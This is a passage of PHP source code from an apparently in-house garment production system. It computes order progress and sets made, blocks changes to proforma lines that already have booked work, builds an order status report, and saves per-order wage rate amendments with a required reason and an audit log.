            $st[$pos] ??= ['name' => $sg['name'], 'need' => 0.0, 'done' => 0.0];
            $st[$pos]['need'] += $need; $st[$pos]['done'] += $thr;
            if ($thr < $need - 0.0001) {
                $r = $thr / $need;
                if ($worst === null || $pos < $worst[0] || ($pos === $worst[0] && $r < $worst[1]))
                    $worst = [$pos, $r, $p['part_name'] . ' (' . $sg['name'] . ')'];
            }
        }
    }
    ksort($st);
    $last = $st ? $st[array_key_last($st)] : null;
    /* SETS MADE ARE THE EXACT TRUTH PER SIZE (owner, 22 Nov 2026). For a
       product of two or more parts the line is finished only by Make Sets
       credited to this order line; a one-part product finishes at its last
       stage, as before. */
    $nParts = count(zp_product_parts((int)$l['product_id']));
    $sets = zp_sets_made_map()[$it] ?? 0.0;
    $ordered = (float)($l['ordered_qty'] ?? 0);
    $stagePct = ($last && $last['need'] > 0) ? round($last['done'] / $last['need'] * 100, 1) : 0.0;
    $isSet = $nParts >= 2;
    return ['stages' => $st, 'behind' => $worst ? $worst[2] : '', 'no_size' => $noSize, 'over' => $over,
            'sets' => $sets, 'is_set' => $isSet, 'stage_pct' => $stagePct, 'pp' => $pp,
            'pct' => $isSet ? ($ordered > 0 ? round(min(100, $sets / $ordered * 100), 1) : 0.0) : $stagePct];
}

/* ============================================================
   A PROFORMA LINE THAT ALREADY HAS WORK BOOKED ON IT
   ============================================================
   (found 22 Nov 2026: 2,000 duvet covers cut on a DOUBLE line that the
   proforma later said was 1,500 sets — the save changed the order under
   work already booked, and nothing said so.)

   The booking screen checks every booking against the order. What it cannot
   see is the order changing AFTERWARDS. So a line with active work on it may
   not be removed, may not change product or size, and may not drop below
   what is already booked. Cancel or reduce the work first (Correct Entries),
   then change the order.

   zp_booked_lines(): per order line, what is booked — [item_id => ['n',
   'pid', 'ops' => [part_id => [op_id => qty]], 'set' => [op_id => qty]]].
   zp_line_min_qty(): the lowest order quantity the booked work allows.
   zp_line_change_problems(): the refusals for one posted proforma. */
function zp_booked_lines(int $pfid): array {
    $out = [];
    try {
        $st = db()->prepare("SELECT proforma_item_id it, product_id pid, COALESCE(op_kind,'part') k, COALESCE(part_id,0) pt, op_id, stage, SUM(qty) q, COUNT(*) n
                             FROM zp_entries WHERE status='active' AND proforma_id=? GROUP BY proforma_item_id, product_id, k, pt, op_id, stage");
        $st->execute([$pfid]);
        foreach ($st->fetchAll() as $r) {
            $it = (int)$r['it'];
            $out[$it] ??= ['n' => 0, 'pid' => (int)$r['pid'], 'ops' => [], 'set' => []];
            $out[$it]['n'] += (int)$r['n'];
            /* CUTTING IS OPEN, so cut pieces never fix a minimum order quantity;
               only work after cutting does (it was planned against the order) */
            if ($r['k'] === 'part' && zp_is_cutting((string)$r['stage'])) continue;
            if ($r['k'] === 'part') $out[$it]['ops'][(int)$r['pt']][(int)$r['op_id']] = (float)$r['q'];
            else                    $out[$it]['set'][(int)$r['op_id']] = (float)$r['q'];
        }
    } catch (Throwable $e) {}
    return $out;
}
/* [min sets, what forces it] for one line as it would be: product, size, qty */
function zp_line_min_qty(array $line, array $booked): array {
    $min = 0.0; $why = '';
    foreach ($booked['ops'] as $pt => $ops) {
        $done = max($ops);
        if ($done <= 0) continue;
        $per = zp_pieces_needed(array_merge($line, ['ordered_qty' => 1]), (int)$pt);
        if ($per <= 0) $per = 1.0;
        $need = ceil(round($done / $per, 4));
        if ($need > $min) {
            $min = $need;
            $nm = '';
            try { $q = db()->prepare('SELECT part_name FROM zp_parts WHERE id=?'); $q->execute([(int)$pt]); $nm = (string)$q->fetchColumn(); } catch (Throwable $e) {}
            $why = rtrim(rtrim(number_format($done, 2), '0'), '.') . ' ' . ($nm ?: 'pieces') . ' already booked'
                 . ($per != 1.0 ? ' (' . rtrim(rtrim(number_format($per, 2), '0'), '.') . ' per set)' : '');
        }
    }
    foreach ($booked['set'] as $q) if ($q > $min) { $min = ceil($q); $why = rtrim(rtrim(number_format($q, 2), '0'), '.') . ' sets already booked'; }
    return [$min, $why];
}
/* $rows: the lines as posted — each ['id','pid','sid','size','qty','name'] */
function zp_line_change_problems(int $pfid, array $rows): array {
    $booked = zp_booked_lines($pfid);
    if (!$booked) return [];
    $old = [];
    try {
        $st = db()->prepare('SELECT id item_id, product_id, product_size_id, size, qty ordered_qty, product_name FROM proforma_items WHERE proforma_id=?');
        $st->execute([$pfid]);
        foreach ($st->fetchAll() as $r) $old[(int)$r['item_id']] = $r;
    } catch (Throwable $e) { return []; }
    $posted = [];
    foreach ($rows as $r) if ((int)$r['id'] > 0) $posted[(int)$r['id']] = $r;
    $qn = fn($v) => rtrim(rtrim(number_format((float)$v, 2), '0'), '.');
    $out = [];
    foreach ($booked as $it => $b) {
        if (!isset($old[$it])) continue;                       // a line deleted long ago: nothing to protect here
        $o = $old[$it];
        $label = trim($o['product_name'] . ' ' . $o['size']);
        $tail = ' — ' . $b['n'] . ' booking' . ($b['n'] === 1 ? '' : 's') . ' on it. Cancel or reduce that work on Correct Entries first.';
        if (!isset($posted[$it])) { $out[] = '"' . $label . '" cannot be removed' . $tail; continue; }
        $p = $posted[$it];
        $oldLine = ['item_id' => $it, 'product_id' => (int)($o['product_id'] ?: $b['pid']), 'product_size_id' => (int)$o['product_size_id'], 'size' => (string)$o['size'], 'ordered_qty' => (float)$o['ordered_qty']];
        $newPid = (int)$p['pid'] ?: $oldLine['product_id'];
        if ($newPid !== $oldLine['product_id']) { $out[] = '"' . $label . '": the product cannot change' . $tail; continue; }
        $newLine = array_merge($oldLine, ['product_size_id' => (int)$p['sid'], 'size' => (string)$p['size'], 'ordered_qty' => (float)$p['qty']]);
        $oldSz = zp_line_size_id($oldLine); $newSz = zp_line_size_id($newLine);
        if ($oldSz > 0 && $newSz !== $oldSz) { $out[] = '"' . $label . '": the size cannot change' . $tail; continue; }
        [$min, $why] = zp_line_min_qty($newLine, $b);
        if ((float)$p['qty'] + 0.0001 < $min)
            $out[] = '"' . $label . '": ' . $why . ', so the quantity cannot go below ' . $qn($min) . ' (you entered ' . $qn($p['qty']) . '). Reduce the booked work on Correct Entries first.';
    }
    return $out;
}

/* EVERY ORDER IN PRODUCTION, OR ONE — the Order Status report. One pass over
   the open lines and one grouped query for wages and dates; the browser does
   the filtering. */
function zp_order_status(?int $onlyPf = null): array {
    $prog = zp_progress_map();
    $out = [];
    foreach (zp_open_lines() as $l) {
        $pf = (int)$l['proforma_id'];
        if ($onlyPf !== null && $pf !== $onlyPf) continue;
        $f = zp_line_flow($l, $prog);
        $out[$pf] ??= ['id' => $pf, 'pi_no' => (string)$l['pi_no'], 'customer' => (string)($l['customer_name'] ?? ''),
                       'lines' => [], 'stages' => [], 'ordered' => 0.0, 'wages' => 0.0, 'pcs' => 0.0, 'first' => '', 'last' => ''];
        $o =& $out[$pf];
        $o['ordered'] += (float)$l['ordered_qty'];
        foreach ($f['stages'] as $pos => $sg) {
            $o['stages'][$pos] ??= ['name' => $sg['name'], 'need' => 0.0, 'done' => 0.0];
            $o['stages'][$pos]['need'] += $sg['need']; $o['stages'][$pos]['done'] += $sg['done'];
        }
        $o['lines'][] = ['item' => (int)$l['item_id'], 'product' => (string)$l['product_name'], 'size' => (string)($l['size'] ?? ''),
                         'ordered' => (float)$l['ordered_qty'], 'stages' => $f['stages'], 'behind' => $f['behind'], 'pct' => $f['pct'], 'over' => $f['over'],
                         'sets' => $f['sets'], 'is_set' => $f['is_set'], 'stage_pct' => $f['stage_pct'], 'pp' => $f['pp']];
        $o['sets'] = ($o['sets'] ?? 0) + $f['sets'];
        $o['wsum'] = ($o['wsum'] ?? 0) + $f['pct'] * (float)$l['ordered_qty'];
        $o['over'] = ($o['over'] ?? 0) + count($f['over']);
        unset($o);
    }
    if ($out) {
        try {
            $ids = array_keys($out);
            $st = db()->prepare('SELECT proforma_id, SUM(amount) w, SUM(qty) q, MIN(entry_date) f, MAX(entry_date) l
                                 FROM zp_entries WHERE status=\'active\' AND proforma_id IN (' . implode(',', array_fill(0, count($ids), '?')) . ')
                                 GROUP BY proforma_id');
            $st->execute($ids);
            foreach ($st->fetchAll() as $r) {
                $o =& $out[(int)$r['proforma_id']];
                $o['wages'] = (float)$r['w']; $o['pcs'] = (float)$r['q']; $o['first'] = (string)$r['f']; $o['last'] = (string)$r['l'];
                unset($o);
            }
        } catch (Throwable $e) {}
    }
    /* SWITCHED ON, BUT NOTHING THE FLOOR CAN MAKE (owner, 22 Nov 2026: the
       proforma list said "3 in production", this report showed 2). An order
       whose lines do not resolve to products is listed too, marked
       'Lines not linked', so it is fixed rather than forgotten. */
    try {
        $sql = 'SELECT id, pi_no, customer_name FROM proforma_invoices WHERE production_enabled = 1' . ($onlyPf !== null ? ' AND id = ' . (int)$onlyPf : '');
        foreach (db()->query($sql)->fetchAll() as $r) {
            if (isset($out[(int)$r['id']])) continue;
            $out[(int)$r['id']] = ['id' => (int)$r['id'], 'pi_no' => (string)$r['pi_no'], 'customer' => (string)($r['customer_name'] ?? ''),
                                   'lines' => [], 'stages' => [], 'ordered' => 0.0, 'wages' => 0.0, 'pcs' => 0.0, 'first' => '', 'last' => '', 'nolink' => true];
        }
    } catch (Throwable $e) {}
    foreach ($out as &$o) {
        ksort($o['stages']);
        /* overall = each line's own finish (sets made for a set, last stage for a
           one-part product), weighted by what the line ordered */
        $o['pct'] = $o['ordered'] > 0 ? round(($o['wsum'] ?? 0) / $o['ordered'], 1) : 0.0;
        /* NOT STARTED / IN PROGRESS / STALLED / DONE. Stalled = started, not
           finished, and nothing booked for 7 days. No due dates: the owner
           said the delivery date on proformas is not reliable enough. */
        $o['status'] = !empty($o['nolink']) ? 'nolink'
                     : ($o['last'] === '' ? 'new'
                     : ($o['pct'] >= 99.95 ? 'done'
                     : ($o['last'] < date('Y-m-d', strtotime('-7 days')) ? 'stalled' : 'run')));
    }
    unset($o);
    return $out;
}

/* ORDER PROGRESS for the dashboard — now the same measure as the Order Status
   report: the LAST stage the line goes through, pieces through every one of
   its operations. It used to add all stitching operations together, so two
   operations on half the pieces read as finished. */
function zp_order_progress(): array {
    $prog = zp_progress_map();
    $out  = [];
    foreach (zp_open_lines() as $l) {
        $f = zp_line_flow($l, $prog);
        $first = $f['stages'] ? reset($f['stages']) : ['need' => 0, 'done' => 0];
        $last  = $f['stages'] ? end($f['stages'])   : ['need' => 0, 'done' => 0, 'name' => ''];
        $out[] = [
            'item_id' => (int)$l['item_id'], 'proforma_id' => (int)$l['proforma_id'], 'pi_no' => $l['pi_no'],
            'customer' => $l['customer_name'], 'product' => $l['product_name'],
            'size' => $l['size'], 'ordered' => (float)$l['ordered_qty'],
            'needed' => (float)$last['need'], 'cut' => (float)$first['done'], 'stitched' => (float)$last['done'],
            'last_stage' => (string)($last['name'] ?? ''),
            'pct' => $f['no_size'] ? 0.0 : $f['pct'],
            'no_size' => $f['no_size'],
            'size_problem' => $f['no_size'] ? zp_size_problem($l) : '',
            'behind' => $f['behind'] !== '' ? [$f['behind']] : [],
        ];
    }
    usort($out, fn($a, $b) => $a['pct'] <=> $b['pct']);
    return $out;
}

/* ============================================================
   PER-ORDER RATE AMENDMENTS
   ============================================================ */
function zp_order_rate_save(int $proformaId, int $opId, float $rate, string $reason, ?int $userId = null): array {
    zp_ensure_schema();
    $reason = trim($reason);
    if ($proformaId <= 0 || $opId <= 0) return ['ok' => false, 'error' => 'Pick the order and the operation.'];
    if ($rate < 0) return ['ok' => false, 'error' => 'A rate cannot be negative.'];
    /* A REASON IS NOT OPTIONAL. An amended rate that nobody can explain six
       months later is indistinguishable from a mistake. */
    if ($reason === '') return ['ok' => false, 'error' => 'Give the reason for this order paying a different rate.'];

    $opSt = db()->prepare("SELECT o.*, p.part_name FROM zp_part_ops o JOIN zp_parts p ON p.id=o.part_id WHERE o.id=?");
    $opSt->execute([$opId]);
    $op = $opSt->fetch();
    if (!$op) return ['ok' => false, 'error' => 'That operation no longer exists.'];

    $cur = db()->prepare("SELECT rate FROM zp_order_rates WHERE proforma_id=? AND op_id=?");
    $cur->execute([$proformaId, $opId]);
    $old = $cur->fetchColumn();
    $old = $old === false ? (float)$op['rate'] : (float)$old;

    db()->prepare("INSERT INTO zp_order_rates (proforma_id, op_id, rate, reason, created_by)
                   VALUES (?,?,?,?,?)
                   ON DUPLICATE KEY UPDATE rate=VALUES(rate), reason=VALUES(reason), created_by=VALUES(created_by)")
        ->execute([$proformaId, $opId, round($rate, 2), mb_substr($reason, 0, 255), $userId]);

    zp_rate_log($opId, $proformaId, $op['part_name'], $op['operation_name'], $old, round($rate, 2), $reason, $userId);
    return ['ok' => true, 'error' => ''];
}

/* Clearing an amendment puts the order back on the standard rate FROM NOW ON.
   Wages already booked keep the rate they were paid at — that is what
   rate_applied is for, and it is why this is safe to undo. */
function zp_order_rate_clear(int $proformaId, int $opId, ?int $userId = null): void {
    zp_ensure_schema();
    $opSt = db()->prepare("SELECT o.*, p.part_name FROM zp_part_ops o JOIN zp_parts p ON p.id=o.part_id WHERE o.id=?");
    $opSt->execute([$opId]);
    $op = $opSt->fetch();
    $cur = db()->prepare("SELECT rate FROM zp_order_rates WHERE proforma_id=? AND op_id=?");
    $cur->execute([$proformaId, $opId]);
    $old = $cur->fetchColumn();
    db()->prepare("DELETE FROM zp_order_rates WHERE proforma_id=? AND op_id=?")->execute([$proformaId, $opId]);
    if ($op) zp_rate_log($opId, $proformaId, $op['part_name'], $op['operation_name'],
                         $old === false ? null : (float)$old, (float)$op['rate'],
                         'Amendment removed — back to the standard rate', $userId);
}

/* Orders that can carry an amendment, EACH ONE MARKED WITH WHETHER ANYTHING IS
 * ACTUALLY IN PLAY ON IT.
 *
 * Switching an order on for production is not the same as having made
 * something for it. Most of the list is normally orders where nobody has cut a
 * single piece, and burying the two orders that are running inside forty that
 * are not is how the wrong order gets amended.
 *
 * So each row now carries:
 *   worked_ops   how many operations have real booked work on this order
 *   amend_count  how many amendments this order already carries
 *   active       either of those is greater than zero
 *
 * Nothing is removed from the list — the screen groups on this instead, because
 * the honest time to amend a rate is BEFORE the work is booked, and an order
 * that has been dropped from the list cannot be amended at all. */
function zp_rate_orders(): array {
    zp_ensure_schema(); zp_orders_schema();
    try {
        $rows = db()->query("SELECT pf.id, pf.pi_no, pf.customer_name
                             FROM proforma_invoices pf
                             WHERE pf.production_enabled = 1
                             ORDER BY pf.id DESC LIMIT 200")->fetchAll();
    } catch (Throwable $e) { return []; }
    if (!$rows) return [];

    $worked = []; $amends = [];
    try {
        foreach (db()->query("SELECT proforma_id, COUNT(DISTINCT op_id) c
                              FROM zp_entries WHERE status='active' GROUP BY proforma_id")->fetchAll() as $r)
            $worked[(int)$r['proforma_id']] = (int)$r['c'];
    } catch (Throwable $e) {}
    try {
        foreach (db()->query("SELECT proforma_id, COUNT(*) c FROM zp_order_rates GROUP BY proforma_id")->fetchAll() as $r)
            $amends[(int)$r['proforma_id']] = (int)$r['c'];
    } catch (Throwable $e) {}

    foreach ($rows as &$r) {
        $id = (int)$r['id'];
        $r['worked_ops']  = $worked[$id] ?? 0;
        $r['amend_count'] = $amends[$id] ?? 0;
        $r['active']      = ($r['worked_ops'] > 0 || $r['amend_count'] > 0);
    }
    unset($r);
    return $rows;
}

function zp_booked_on_order(int $proformaId): array {
    zp_ensure_schema();
    $out = [];
    try {
        $st = db()->prepare("SELECT op_id, SUM(qty) q, SUM(amount) amt
                             FROM zp_entries WHERE status='active' AND proforma_id=? GROUP BY op_id");
        $st->execute([$proformaId]);
        foreach ($st->fetchAll() as $r) $out[(int)$r['op_id']] = ['qty' => (float)$r['q'], 'amt' => (float)$r['amt']];
    } catch (Throwable $e) {}
    return $out;
}

/* ============================================================
   ORDER RATES PAGE — everything one order carries, in one read
   (owner, 26 Nov 2026: "by operation" and "by PI line", skip, add,
   save without a reload)
   ============================================================ */
/* Every set job one line carries, on or skipped, with what it has made.
   kind 'set' = the line follows the product's list; 'line' = its own copy. */
function zp_line_set_all(int $it, int $pid, int $szId, array $prog, array $booked): array {
    $rates = zp_set_rate_map($pid); $std = [];
    foreach (zp_set_ops($pid, false) as $o) $std[(int)$o['id']] = zp_set_rate_for((int)$o['id'], (float)$o['rate'], $rates, $szId);
    $rows = [];
    if (zp_line_has_own_set($it)) {
        try {
            $st = db()->prepare("SELECT * FROM zp_line_set_ops WHERE proforma_item_id=? ORDER BY seq, id"); $st->execute([$it]);
            foreach ($st->fetchAll() as $r) $rows[] = ['id' => (int)$r['id'], 'kind' => 'line', 'set_op_id' => (int)($r['set_op_id'] ?? 0),
                'stage_id' => (int)($r['stage_id'] ?? 0), 'name' => (string)$r['operation_name'], 'rate' => (float)$r['rate'], 'on' => (bool)$r['is_active'],
                'lim' => isset($r['limit_qty']) && $r['limit_qty'] !== null ? (float)$r['limit_qty'] : null];
        } catch (Throwable $e) {}
    } else {
        foreach (zp_set_ops($pid, true) as $o) $rows[] = ['id' => (int)$o['id'], 'kind' => 'set', 'set_op_id' => (int)$o['id'],
            'stage_id' => (int)($o['stage_id'] ?? 0), 'name' => (string)$o['operation_name'], 'rate' => $std[(int)$o['id']], 'on' => true, 'lim' => null];
    }
    $out = [];
    foreach ($rows as $w) {
        $b = $booked[$w['kind'] . ':' . $w['id']] ?? [0, 0];
        if ($w['kind'] === 'line' && $w['set_op_id'] > 0) { $b2 = $booked['set:' . $w['set_op_id']] ?? [0, 0]; $b = [$b[0] + $b2[0], $b[1] + $b2[1]]; }
        $out[] = ['key' => $it . ':' . $w['kind'] . ':' . $w['id'], 'name' => $w['name'], 'stage_id' => $w['stage_id'],
                  'stage' => $w['stage_id'] > 0 ? zp_stage_name($w['stage_id']) : '', 'rate' => round($w['rate'], 2),
                  'std' => $w['set_op_id'] > 0 && isset($std[$w['set_op_id']]) ? round($std[$w['set_op_id']], 2) : null,
                  'added' => $w['set_op_id'] === 0, 'on' => $w['on'], 'done' => round(zp_set_done($prog, $it, $w), 2), 'lim' => $w['lim'],
                  'bq' => round($b[0], 2), 'ba' => round($b[1], 2)];
    }
    return $out;
}

/* Gives a line its own copy of the product's set work if it has none, and
   returns [key => line row id] for its rows, under both the old 'set' key and
   the new 'line' key — so a change typed before the copy still lands. */
function zp_line_set_own(int $it, int $pid, int $szId): array {
    if (!zp_line_has_own_set($it) && zp_set_ops($pid, true)) {
        $r = zp_line_take_set_copy($it, $pid, $szId);
        if (!$r['ok']) throw new RuntimeException($r['error']);
    }
    $map = [];
    $st = db()->prepare("SELECT id, set_op_id FROM zp_line_set_ops WHERE proforma_item_id=?"); $st->execute([$it]);
    foreach ($st->fetchAll() as $r) {
        $map[$it . ':line:' . (int)$r['id']] = (int)$r['id'];
        if ($r['set_op_id'] !== null) $map[$it . ':set:' . (int)$r['set_op_id']] = (int)$r['id'];
    }
    return $map;
}

function zp_order_sheet(int $pf): array {
    zp_ensure_schema();
    zp_line_ctx(true);
    $order = null;
    foreach (zp_rate_orders() as $o) if ((int)$o['id'] === $pf) { $order = $o; break; }
    if (!$order) return ['ok' => false, 'error' => 'That order is not switched on for production.'];
    $cur = ''; $price = []; $no = []; $desc = [];
    try {
        $st = db()->prepare("SELECT currency FROM proforma_invoices WHERE id=?"); $st->execute([$pf]); $cur = (string)$st->fetchColumn();
        $st = db()->prepare("SELECT id, unit_price, description FROM proforma_items WHERE proforma_id=? ORDER BY sort_order, id"); $st->execute([$pf]);
        $k = 0; foreach ($st->fetchAll() as $r) { $price[(int)$r['id']] = (float)$r['unit_price']; $no[(int)$r['id']] = ++$k; $desc[(int)$r['id']] = trim((string)($r['description'] ?? '')); }
    } catch (Throwable $e) {}
    $booked = []; $byRate = [];
    try {
        $st = db()->prepare("SELECT proforma_item_id it, op_id, rate_applied r, SUM(qty) q, SUM(amount) a FROM zp_entries WHERE status='active' AND proforma_id=? GROUP BY proforma_item_id, op_id, rate_applied");
        $st->execute([$pf]);
        foreach ($st->fetchAll() as $r) {
            $it = (int)$r['it']; $op = (int)$r['op_id'];
            $booked[$it][$op][0] = ($booked[$it][$op][0] ?? 0) + (float)$r['q'];
            $booked[$it][$op][1] = ($booked[$it][$op][1] ?? 0) + (float)$r['a'];
            $byRate[$it][$op][] = [round((float)$r['r'], 2), round((float)$r['q'], 2)];   // what was paid at each rate
        }
    } catch (Throwable $e) {}
    $setBooked = [];
    try {
        $st = db()->prepare("SELECT proforma_item_id it, op_kind k, op_id, SUM(qty) q, SUM(amount) a FROM zp_entries WHERE status='active' AND proforma_id=? AND op_kind IN ('set','line') GROUP BY proforma_item_id, op_kind, op_id");
        $st->execute([$pf]);
        foreach ($st->fetchAll() as $r) $setBooked[(int)$r['it']][$r['k'] . ':' . (int)$r['op_id']] = [(float)$r['q'], (float)$r['a']];
    } catch (Throwable $e) {}
    $tierOut = fn($t) => $t ? array_map(fn($x) => ['qty' => $x[0], 'rate' => round($x[1], 2)], $t) : null;
    $c = zp_line_ctx(); $orate = zp_order_rate_map($pf); $prog = zp_progress_map();
    $ops = []; $lines = [];
    $opRow = function (array $o, string $part) use (&$ops, $orate, $c, $pf, $tierOut) {
        $id = (int)$o['id'];
        if (!isset($ops[$id])) $ops[$id] = ['id' => $id, 'part_id' => (int)$o['part_id'], 'part' => $part, 'op' => (string)$o['operation_name'],
            'stage' => zp_stage_name((int)($o['stage_id'] ?: zp_stage_id_for((string)$o['stage']))) ?: (string)$o['stage'],
            'std' => round((float)$o['rate'], 2), 'orate' => array_key_exists($id, $orate) ? round((float)$orate[$id], 2) : null,
            'oskip' => isset($c['skip'][$pf][0][$id]), 'lim' => isset($c['lim'][$id]) ? round($c['lim'][$id], 2) : null, 'otier' => $tierOut($c['tier'][$pf][0][$id] ?? null), 'extra' => !empty($o['only_proforma_id']) ? 1 : 0, 'extra_item' => (int)($o['only_item_id'] ?? 0),
            'lines' => []];
    };
    foreach (zp_open_lines() as $l) {
        if ((int)$l['proforma_id'] !== $pf) continue;
        $it = (int)$l['item_id']; $pid = (int)$l['product_id'];
        $szRates = zp_op_rate_map($pid); $szId = zp_line_size_id($l);
        $L = ['item' => $it, 'no' => $no[$it] ?? 0, 'prod' => trim((string)$l['product_name']), 'size' => (string)($l['size'] ?? ''),
              'qty' => (float)$l['ordered_qty'], 'price' => $price[$it] ?? 0.0, 'desc' => mb_substr($desc[$it] ?? '', 0, 160), 'parts' => []];
        foreach (zp_product_parts($pid) as $p) {
            $pt = (int)$p['id']; $need = zp_pieces_needed($l, $pt); if ($need === ZP_NO_SIZE) $need = 0.0;
            /* every operation this line could carry: its own list, plus the
               skipped ones (so they can be switched back on) */
            $cand = zp_part_ops($pt, true);
            foreach ($c['extra'][$pt] ?? [] as $x) if ((int)$x['only_proforma_id'] === $pf && ((int)$x['only_item_id'] === 0 || (int)$x['only_item_id'] === $it)) $cand[] = $x;
            $rows = [];
            foreach ($cand as $o) {
                $id = (int)$o['id']; $opRow($o, (string)$p['part_name']);
                if (!in_array($it, $ops[$id]['lines'], true)) $ops[$id]['lines'][] = $it;
                $done = (float)($prog['op'][$it][$pt][$id] ?? 0);
                $rows[] = ['id' => $id, 'base' => round(zp_rate_for($id, (float)$o['rate'], [], $szRates, $szId), 2),
                           'lrate' => isset($c['lrate'][$it][$id]) ? round($c['lrate'][$it][$id], 2) : null,
                           'lskip' => isset($c['skip'][$pf][$it][$id]), 'need' => round($need, 2), 'done' => round($done, 2),
                           'bq' => round($booked[$it][$id][0] ?? 0, 2), 'ba' => round($booked[$it][$id][1] ?? 0, 2),
                           'ltier' => $tierOut($c['tier'][$pf][$it][$id] ?? null), 'paid' => $byRate[$it][$id] ?? []];
            }
            $L['parts'][] = ['part_id' => $pt, 'part' => (string)$p['part_name'], 'ops' => $rows];
        }
        /* SET / PACK WORK of this line, per set — skipped rows included so
           they can be switched back on (26 Nov 2026) */
        $L['own_set'] = zp_line_has_own_set($it);
        $L['sets'] = zp_line_set_all($it, $pid, $szId, $prog, $setBooked[$it] ?? []);
        $lines[] = $L;
    }
    usort($lines, fn($a, $b) => $a['no'] <=> $b['no']);
    $stages = array_map(fn($s) => ['id' => (int)$s['id'], 'name' => (string)$s['name']], zp_stage_all(true));
    return ['ok' => true, 'order' => ['id' => $pf, 'pi_no' => (string)$order['pi_no'], 'customer' => (string)($order['customer_name'] ?? ''), 'currency' => $cur],
            'ops' => array_values($ops), 'lines' => $lines, 'stages' => $stages];
}

/* ALL THE CHANGES OF ONE SAVE, UNDER ONE REASON — all or nothing.
   $ch = ['orate' => {op: "7.50"|""}, 'lrate' => {"item:op": ...}, 'oskip' => {op: true|false},
          'lskip' => {"item:op": bool}, 'add' => [{item, part, stage, name, rate}], 'remove' => [op ids],
          'tiers' => {"o:op"|"l:item:op": [{qty, rate}, ...] | []},
          'sets' => {"item:kind:id": {rate?, skip?}}, 'sadd' => [{items: [item ids], name, stage, rate}]] */
function zp_order_sheet_save(int $pf, array $ch, string $reason, int $userId): array {
    $reason = trim($reason);
    $sheet = zp_order_sheet($pf);
    if (!$sheet['ok']) return $sheet;
    if ($reason === '') return ['ok' => false, 'error' => 'Give the reason for this change — it is kept with it.'];
    $opInfo = []; foreach ($sheet['ops'] as $o) $opInfo[$o['id']] = $o;
    $lineOp = []; $lineParts = [];
    foreach ($sheet['lines'] as $l) foreach ($l['parts'] as $p) { $lineParts[$l['item']][$p['part_id']] = $p['part']; foreach ($p['ops'] as $o) $lineOp[$l['item'] . ':' . $o['id']] = $o; }
    $stageOk = []; foreach ($sheet['stages'] as $s) $stageOk[$s['id']] = $s['name'];
    $num = function ($v) { $v = str_replace(',', '', trim((string)$v)); return is_numeric($v) && (float)$v >= 0 && (float)$v <= 100000 ? round((float)$v, 2) : null; };
    $todo = []; $bad = [];
    foreach ((array)($ch['orate'] ?? []) as $op => $v) {
        $op = (int)$op; if (!isset($opInfo[$op])) { $bad[] = 'An operation that is not on this order was sent.'; continue; }
        if (trim((string)$v) === '') { if ($opInfo[$op]['orate'] !== null) $todo[] = ['oclear', $op]; continue; }
        $r = $num($v); if ($r === null) { $bad[] = '"' . $v . '" is not a rate.'; continue; }
        $todo[] = ['orate', $op, $r];
    }
    foreach ((array)($ch['lrate'] ?? []) as $k => $v) {
        if (!isset($lineOp[$k])) { $bad[] = 'An operation that is not on that line was sent.'; continue; }
        [$it, $op] = array_map('intval', explode(':', $k));
        if (trim((string)$v) === '') { if ($lineOp[$k]['lrate'] !== null) $todo[] = ['lclear', $it, $op]; continue; }
        $r = $num($v); if ($r === null) { $bad[] = '"' . $v . '" is not a rate.'; continue; }
        $todo[] = ['lrate', $it, $op, $r];
    }
    foreach ((array)($ch['oskip'] ?? []) as $op => $on) {
        $op = (int)$op; if (!isset($opInfo[$op])) { $bad[] = 'An operation that is not on this order was sent.'; continue; }
        if ((bool)$on !== $opInfo[$op]['oskip']) $todo[] = ['oskip', $op, (bool)$on];
    }
    foreach ((array)($ch['lskip'] ?? []) as $k => $on) {
        if (!isset($lineOp[$k])) { $bad[] = 'An operation that is not on that line was sent.'; continue; }
        [$it, $op] = array_map('intval', explode(':', $k));
        if ((bool)$on !== $lineOp[$k]['lskip']) $todo[] = ['lskip', $it, $op, (bool)$on];
    }
    foreach ((array)($ch['add'] ?? []) as $a) {
        $it = (int)($a['item'] ?? 0); $pt = (int)($a['part'] ?? 0); $sg = (int)($a['stage'] ?? 0);
        $name = trim(preg_replace('/\s+/u', ' ', (string)($a['name'] ?? '')) ?? ''); $r = $num($a['rate'] ?? '');
        $onPart = $it > 0 ? isset($lineParts[$it][$pt]) : (bool)array_filter($lineParts, fn($ps) => isset($ps[$pt]));
        if (!$onPart) { $bad[] = 'A new operation must be on a part this ' . ($it ? 'line' : 'order') . ' makes.'; continue; }
        if (!isset($stageOk[$sg])) { $bad[] = 'Choose the stage of the new operation.'; continue; }
        if ($name === '' || mb_strlen($name) > 120) { $bad[] = 'Give the new operation a name (up to 120 letters).'; continue; }
        if ($r === null) { $bad[] = 'Give the new operation a rate.'; continue; }
        $lq = trim((string)($a['qty'] ?? '')) === '' ? null : $num($a['qty']);
        if ($lq !== null && $it === 0) { $bad[] = 'A quantity can be given only to an operation added for one line.'; continue; }
        if (trim((string)($a['qty'] ?? '')) !== '' && ($lq === null || $lq <= 0)) { $bad[] = 'The quantity of a new operation must be above 0 (leave it empty for all pieces).'; continue; }
        $todo[] = ['add', $it, $pt, $sg, $name, $r, $lq];
    }
    /* A SPLIT: "o:op" for the whole order, "l:item:op" for one line;
       [{qty, rate}, ...] — every step but the last has a quantity, the last is
       "the rest". An empty list takes the split off. */
    foreach ((array)($ch['tiers'] ?? []) as $k => $list) {
        $kp = explode(':', (string)$k);
        if ($kp[0] === 'o' && count($kp) === 2 && isset($opInfo[(int)$kp[1]])) { $it = 0; $op = (int)$kp[1]; $was = $opInfo[$op]['otier']; }
        elseif ($kp[0] === 'l' && count($kp) === 3 && isset($lineOp[(int)$kp[1] . ':' . (int)$kp[2]])) { $it = (int)$kp[1]; $op = (int)$kp[2]; $was = $lineOp[$it . ':' . $op]['ltier']; }
        else { $bad[] = 'A split was sent for an operation that is not on this order.'; continue; }
        $list = array_values((array)$list);
        if (!$list) { if ($was) $todo[] = ['tier', $it, $op, []]; continue; }
        if (count($list) < 2 || count($list) > 6) { $bad[] = 'A split needs 2 to 6 steps.'; continue; }
        $steps = []; $ok = true;
        foreach ($list as $i => $x) {
            $r = $num($x['rate'] ?? ''); $last = $i === count($list) - 1;
            $q = $last ? null : $num($x['qty'] ?? '');
            if ($r === null || (!$last && ($q === null || $q <= 0))) { $ok = false; break; }
            $steps[] = [$q, $r];
        }
        if (!$ok) { $bad[] = 'Every step of a split needs a quantity above 0 and a rate (the last step is "the rest").'; continue; }
        $same = $was && count($was) === count($steps);
